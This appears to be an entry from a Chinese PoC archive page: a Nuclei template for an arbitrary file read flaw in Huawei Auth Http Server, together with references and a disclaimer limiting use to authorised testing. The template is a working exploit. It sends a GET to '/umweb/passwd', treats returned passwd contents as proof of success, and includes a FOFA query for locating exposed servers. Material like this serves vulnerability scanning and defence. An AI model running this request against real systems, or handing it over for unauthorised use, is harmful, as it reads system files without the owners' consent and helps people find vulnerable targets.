---
title: 'huawei-authhttp-lfi: Huawei Auth Http Server - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: Huawei Auth Http Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-authhttp-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Kl5KZf_v9qAh9kJ-dCnJf3303QH7TdJ-7c8eNu271odkbdA28jXatBgQ2V0saXzUjp82UpdkNdrHH9OVDlUgZHt1lECFJ_ReTXvy0h5FNXrP-XoY
references:
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/huawei/huawei-auth-http-server-fileread.yaml
- https://s4e.io/tools/huawei-auth-http-server-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-authhttp-lfi.yaml
---

# huawei-authhttp-lfi: Huawei Auth Http Server - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kl5KZf_v9qAh9kJ-dCnJf3303QH7TdJ-7c8eNu271odkbdA28jXatBgQ2V0saXzUjp82UpdkNdrHH9OVDlUgZHt1lECFJ_ReTXvy0h5FNXrP-XoY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei Auth Http Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei Auth HTTP Server is vulnerable to Arbitrary File Read.

## PoC

```yaml
id: huawei-authhttp-lfi

info:
  name: Huawei Auth Http Server - Arbitrary File Read
  author: DhiyaneshDk
  severity: high
  description: Huawei Auth HTTP Server is vulnerable to Arbitrary File Read.
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIxMTg1ODAwNw==&mid=2247498499&idx=1&sn=6850c3e9a3df795e48ba9a10c9772ddd
    - https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/huawei-auth-http-readfile.py
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: server="Huawei Auth-Http Server 1.0"
  tags: lfi,huawei,authhttp,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/umweb/passwd"

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "Huawei Auth-Http Server"

      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009042545177d6a693d33297a54b6f4ac4335677a74dcf97bd9a9dcf928e1ad4dc022035312c845e9511e1a9a1e61c3f7e81b090a16a365bacda0673199cfde4c59acd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huawei-authhttp-lfi-huawei-auth-http-server-arbitrary-file-read.yaml`](../../pocs/2025/2025_huawei-authhttp-lfi-huawei-auth-http-server-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/huawei/huawei-auth-http-server-fileread.yaml
- https://s4e.io/tools/huawei-auth-http-server-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-authhttp-lfi.yaml
